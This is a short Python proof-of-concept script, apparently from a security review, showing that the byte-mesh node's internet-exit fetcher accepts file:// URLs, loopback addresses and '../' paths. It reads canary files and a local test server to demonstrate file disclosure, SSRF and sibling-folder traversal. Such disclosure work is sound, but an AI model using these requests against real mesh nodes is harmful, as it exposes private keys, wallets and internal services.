"""PoC E1: the internet-exit of byte-mesh (mesh node) passes the requester's URL to urllib without a scheme/host filter.
Local only: reads a canary file this script creates itself, via the same code path a remote peer reaches
(mesh/node.py::_destination kind 'web' -> internet_exit.prepare(Fetcher(), a['url'], a['form']))."""
import os, sys, tempfile, gzip, pathlib, http.server, threading
sys.path.insert(0, os.environ.get("BYTE_MESH_DIR", os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "byte-mesh")))
from mesh import internet_exit as ie

d = tempfile.mkdtemp(prefix="byte_sr_")
canary = os.path.join(d, "secret.txt")
open(canary, "w").write("CANARY-SECRET-12345 (stands for ~/.ssh/id_ed25519, wallet files, ...)")
res = ie.prepare(ie.Fetcher(), pathlib.Path(canary).as_uri(), "reader_mode")
page = gzip.decompress(res["content"]).decode()
print("file:// ->", "CANARY-SECRET-12345" in page)

# loopback SSRF: a service that only listens on 127.0.0.1 (stands for router admin / node API / metadata)
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.send_header("Content-Type", "text/plain"); self.end_headers()
        self.wfile.write(b"INTERNAL-ONLY-SERVICE")
    def log_message(self, *a): pass
s = http.server.HTTPServer(("127.0.0.1", 0), H)
threading.Thread(target=s.serve_forever, daemon=True).start()
res = ie.prepare(ie.Fetcher(), f"http://127.0.0.1:{s.server_port}/", "reader_mode")
print("loopback SSRF ->", "INTERNAL-ONLY-SERVICE" in gzip.decompress(res["content"]).decode())
s.shutdown()

# E2: prefix check without separator in Fetcher(folder)
base = tempfile.mkdtemp(prefix="byte_sr_pages_")
os.makedirs(os.path.join(base, "pc")); os.makedirs(os.path.join(base, "pc-private"))
open(os.path.join(base, "pc", "index.html"), "w").write("<p>public</p>")
open(os.path.join(base, "pc-private", "x.txt"), "w").write("SIBLING-SECRET")
try:
    raw, *_ = ie.Fetcher(os.path.join(base, "pc")).fetch("http://byte.internal/../pc-private/x.txt")
    print("sibling-folder traversal ->", b"SIBLING-SECRET" in raw)
except Exception as e:
    print("sibling-folder traversal -> blocked", e)
